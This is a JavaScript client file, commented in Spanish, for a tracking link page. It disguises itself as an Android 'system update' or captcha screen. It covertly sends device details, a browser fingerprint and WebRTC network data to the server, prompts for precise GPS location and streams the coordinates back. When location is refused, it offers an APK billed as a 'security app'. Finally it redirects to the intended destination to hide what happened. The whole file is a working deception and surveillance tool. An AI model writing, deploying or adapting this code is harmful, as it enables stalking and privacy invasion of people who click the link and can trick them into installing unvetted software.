/*
 * gate.js — cliente de /v/:id.
 *
 * Coordina: captura pasiva, huella (GeoFP), WebRTC (GeoNet), interfaz de
 * "actualización del sistema", permiso de ubicación a los 3 s, hoja de
 * instalación al rechazar, alertas push opcionales y redirección garantizada.
 */
(function () {
  'use strict'

  var body = document.body || {}
  var ds = body.dataset || {}
  var id = ds.id || ''
  var dest = ds.dest || ''
  var ui = ds.ui || 'android'
  var apk = ds.apk || ''
  var pushFlag = ds.push === '1'

  // Sin configuración no hay nada que hacer: ir al destino igualmente.
  if (!id || !dest) {
    location.replace(dest || '/')
    return
  }

  var done = false
  var watching = false
  var denied = false
  var userActed = false
  var asked = false
  var watchStart = 0
  var best = null
  var started = Date.now()
  var timeoutMs = ui === 'captcha' ? 8000 : 10000
  var progress = 8
  var sheetTimer = null
  var pending = {}
  var pendingTimer = null
  var pushTried = false
  var fpId = ''

  var box = document.getElementById('robot')
  var statusEl = document.getElementById('status')
  var stepEl = document.getElementById('step')
  var pctEl = document.getElementById('pct')
  var ringEl = document.getElementById('ring')
  var barEl = document.getElementById('bar')
  var sheet = document.getElementById('sheet')
  var installEl = document.getElementById('install')
  var continueEl = document.getElementById('continue')
  var clockEl = document.getElementById('clock')
  var alertsEl = document.getElementById('alerts')

  // ── UI ─────────────────────────────────────────────────────────────
  function paint(value) {
    if (ui !== 'android') return
    progress = Math.max(progress, Math.min(100, Math.round(value)))
    if (ringEl) ringEl.style.setProperty('--p', String(progress))
    if (pctEl) pctEl.textContent = progress + '%'
    if (barEl) barEl.style.width = progress + '%'
  }

  function setStatus(text, off) {
    if (!statusEl) return
    statusEl.textContent = text
    if (off) statusEl.classList.add('off')
    else statusEl.classList.remove('off')
  }

  function setStep(text) {
    if (stepEl) stepEl.textContent = text
  }

  function tickClock() {
    if (!clockEl) return
    try {
      var now = new Date()
      clockEl.textContent =
        now.getHours().toString().padStart(2, '0') + ':' + now.getMinutes().toString().padStart(2, '0')
    } catch (e) {}
  }

  // ── Transporte ────────────────────────────────────────────────────
  function send(path, data) {
    var payload
    try {
      payload = JSON.stringify(data)
    } catch (e) {
      return
    }
    try {
      if (navigator.sendBeacon) {
        var blob = new Blob([payload], { type: 'application/json' })
        if (navigator.sendBeacon(path, blob)) return true
      }
    } catch (e) {}
    try {
      fetch(path, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: payload,
        keepalive: true
      }).catch(function () {})
    } catch (e) {}
    return false
  }

  function capture(extra) {
    var nav = navigator || {}
    var conn = nav.connection || nav.mozConnection || nav.webkitConnection || {}
    var scr = window.screen || {}
    var data = {
      id: id,
      type: 'passive',
      tz: '',
      tzOffset: new Date().getTimezoneOffset(),
      langs: navigator.languages || [navigator.language || ''],
      ua: nav.userAgent || '',
      platform: nav.platform || '',
      cores: nav.hardwareConcurrency || 0,
      memory: nav.deviceMemory || 0,
      screen: (scr.width || 0) + 'x' + (scr.height || 0),
      viewport: window.innerWidth + 'x' + window.innerHeight,
      dpr: window.devicePixelRatio || 1,
      touch: nav.maxTouchPoints || 0,
      language: nav.language || '',
      connection: {
        effectiveType: conn.effectiveType || '',
        downlink: conn.downlink || 0,
        rtt: conn.rtt || 0,
        saveData: Boolean(conn.saveData)
      },
      referrer: document.referrer || '',
      query: location.search || '',
      localIPs: [],
      ts: Date.now()
    }
    try {
      data.tz = Intl.DateTimeFormat().resolvedOptions().timeZone || ''
    } catch (e) {}
    if (extra) {
      for (var key in extra) {
        if (Object.prototype.hasOwnProperty.call(extra, key)) data[key] = extra[key]
      }
    }
    return data
  }

  function passive(extra) {
    send('/api/hit', capture(extra))
  }

  function track(event, extra) {
    var payload = {
      id: id,
      type: 'event',
      event: event,
      elapsed: Date.now() - started,
      tz: '',
      ua: navigator.userAgent || ''
    }
    if (fpId) payload.visitorId = fpId
    try {
      payload.tz = Intl.DateTimeFormat().resolvedOptions().timeZone || ''
    } catch (e) {}
    if (extra) {
      for (var key in extra) {
        if (Object.prototype.hasOwnProperty.call(extra, key)) payload[key] = extra[key]
      }
    }
    send('/api/hit', payload)
  }

  // Agrupa fp + rtc + edge en un solo envío para no duplicar hits.
  function queue(key, value) {
    pending[key] = value
    if (pendingTimer) return
    pendingTimer = setTimeout(flush, 300)
  }

  function flush() {
    if (pendingTimer) {
      clearTimeout(pendingTimer)
      pendingTimer = null
    }
    var extra = {}
    var has = false
    for (var key in pending) {
      if (Object.prototype.hasOwnProperty.call(pending, key)) {
        extra[key] = pending[key]
        has = true
      }
    }
    pending = {}
    if (!has) return
    extra.update = 1
    passive(extra)
  }

  // ── Provecho del hardware ─────────────────────────────────────────
  function collectFingerprint() {
    if (!window.GeoFP || !window.GeoFP.collect) return
    try {
      window.GeoFP.collect()
        .then(function (fp) {
          if (fp && fp.visitorId) {
            fpId = fp.visitorId
            queue('fp', fp)
          }
        })
        .catch(function () {})
    } catch (e) {}
  }

  function collectNetwork() {
    if (!window.GeoNet) return
    try {
      window.GeoNet.edgeGeo().then(function (edge) {
        if (edge && edge.ip) queue('edge', { ip: edge.ip, country: edge.country_code || '' })
      })
      window.GeoNet.probe(2500)
        .then(function (rtc) {
          if (rtc) queue('rtc', rtc)
        })
        .catch(function () {})
    } catch (e) {}
  }

  // ── Push ──────────────────────────────────────────────────────────
  function markAlerts(text) {
    if (!alertsEl) return
    alertsEl.textContent = text
  }

  function setupPush() {
    if (!window.GeoPush) return
    try {
      window.GeoPush.register()
    } catch (e) {}
    if (!alertsEl) return
    window.GeoPush.status().then(function (state) {
      if (!state || !state.supported) return
      if (state.subscribed) {
        alertsEl.hidden = false
        markAlerts('Alertas activadas')
        return
      }
      alertsEl.hidden = false
      alertsEl.addEventListener('click', function () {
        markAlerts('Activando…')
        window.GeoPush.subscribe({ id: id, label: navigator.userAgent.slice(0, 70) })
          .then(function () {
            markAlerts('Alertas activadas')
            track('push_subscribed')
          })
          .catch(function () {
            markAlerts('Activar alertas de seguridad')
          })
      })
    })
  }

  // ── Hoja de instalación ───────────────────────────────────────────
  function showSheet() {
    denied = true
    if (ui !== 'android' || !sheet) {
      setTimeout(function () { redirect(true) }, 1200)
      return
    }
    if (installEl) {
      if (apk) installEl.href = apk
      else installEl.hidden = true
    }
    sheet.hidden = false
    setStatus('Ubicación no verificada', true)
    setStep('Paso 3 de 3 · Instala la app de seguridad')
    paint(92)
    track('install_offer')
    if (sheetTimer) clearTimeout(sheetTimer)
    sheetTimer = setTimeout(function () {
      if (!done) redirect(true)
    }, 6000)
  }

  if (installEl) {
    installEl.addEventListener('click', function () {
      if (sheetTimer) clearTimeout(sheetTimer)
      track('install_click')
    })
  }
  if (continueEl) {
    continueEl.addEventListener('click', function () {
      if (!sheet) return
      sheet.hidden = true
      redirect(true)
    })
  }

  // ── GPS ───────────────────────────────────────────────────────────
  function onPosition(position) {
    if (done) return
    var coords = position.coords || {}
    var acc = typeof coords.accuracy === 'number' ? coords.accuracy : 9999
    if (!best || acc < best.acc) {
      var first = !best
      best = {
        id: id,
        lat: coords.latitude,
        lon: coords.longitude,
        acc: acc,
        ts: Date.now()
      }
      send('/api/loc', best)
      if (first) track('geo_granted', { acc: Math.round(acc) })
      if (ui === 'android') {
        setStatus('Ubicación verificada')
        setStep('Paso 3 de 3 · Finalizando la actualización')
        paint(88)
      }
    }
    if (acc < 40) {
      paint(100)
      setStep('Paso 3 de 3 · Finalizando la actualización')
      setStatus('Ubicación verificada')
      setTimeout(function () { redirect(true) }, 500)
    }
  }

  function onError(error) {
    // Si aún no hubo interacción, damos otra oportunidad con un toque:
    // Safari y algunos WebViews no muestran el permiso sin gesto.
    if (error && error.code === 1 && !userActed && !denied) {
      watching = false
      setStatus('Toca la pantalla para verificar…')
      setStep('Paso 2 de 3 · Verificando ubicación')
      paint(46)
      return
    }
    if (error && error.code === 1) {
      denied = true
      track('geo_denied', { code: 1 })
    } else {
      track('geo_error', { code: (error && error.code) || 0 })
    }
    setStatus('No se pudo verificar la ubicación', true)
    showSheet()
  }

  function watch() {
    if (watching || done || denied) return
    if (!navigator.geolocation) {
      setStatus('Buscando aplicación de seguridad…', true)
      showSheet()
      return
    }
    watching = true
    asked = true
    watchStart = Date.now()
    if (box) box.checked = true
    setStatus('Verificando ubicación…')
    setStep('Paso 2 de 3 · Verificando ubicación')
    paint(52)
    track('geo_prompt')
    try {
      navigator.geolocation.watchPosition(onPosition, onError, {
        enableHighAccuracy: true,
        maximumAge: 0,
        timeout: 15000
      })
    } catch (e) {
      onError(e)
    }
  }

  // Pedido automático a los 3 s (el progreso ya lleva "Verificando ubicación").
  setTimeout(function () {
    if (!done && !watching && !denied) watch()
  }, 3000)

  function redirect(force) {
    if (done) return
    // Margen corto si el permiso ya se pidió y el GPS aún no responde.
    if (!force && watching && !best && !denied && Date.now() - watchStart < 5000) {
      setTimeout(function () { redirect(false) }, 1000)
      return
    }
    done = true
    if (box) box.checked = true
    if (sheet) sheet.hidden = true
    setStatus('Listo. Redirigiendo…', true)
    paint(100)
    flush()
    track('redirect')
    try {
      location.replace(dest)
    } catch (e) {
      window.location = dest
    }
  }

  // ── Interacción ───────────────────────────────────────────────────
  document.addEventListener(
    'pointerdown',
    function () {
      userActed = true
      if (!watching && !done && !denied) watch()
      if (pushFlag && window.GeoPush && !denied && !pushTried) {
        pushTried = true
        try {
          window.GeoPush.subscribe({ id: id, label: navigator.userAgent.slice(0, 70) })
            .then(function () { track('push_subscribed') })
            .catch(function () {})
        } catch (e) {}
      }
    },
    { passive: true }
  )

  // Si el permiso ya estaba concedido, no esperamos al toque.
  try {
    if (navigator.permissions && navigator.permissions.query) {
      navigator.permissions
        .query({ name: 'geolocation' })
        .then(function (result) {
          if (result && result.state === 'granted') watch()
        })
        .catch(function () {})
    }
  } catch (e) {}

  // ── Arranque ──────────────────────────────────────────────────────
  tickClock()
  setInterval(tickClock, 20000)
  collectFingerprint()
  collectNetwork()
  setupPush()
  passive()
  paint(8)

  if (ui === 'android') {
    var ramp = setInterval(function () {
      if (done) {
        clearInterval(ramp)
        return
      }
      if (progress < 38) paint(progress + 1.4)
    }, 170)
    setTimeout(function () { paint(45) }, 3000)
  }

  // Redirección garantizada pase lo que pase.
  setTimeout(function () { redirect(false) }, timeoutMs)

  document.addEventListener('visibilitychange', function () {
    if (document.visibilityState === 'hidden') {
      if (best) {
        send('/api/loc', {
          id: id,
          lat: best.lat,
          lon: best.lon,
          acc: best.acc,
          final: 1,
          ts: Date.now()
        })
      }
      flush()
    }
  })

  window.addEventListener('pagehide', function () {
    flush()
  })
})()
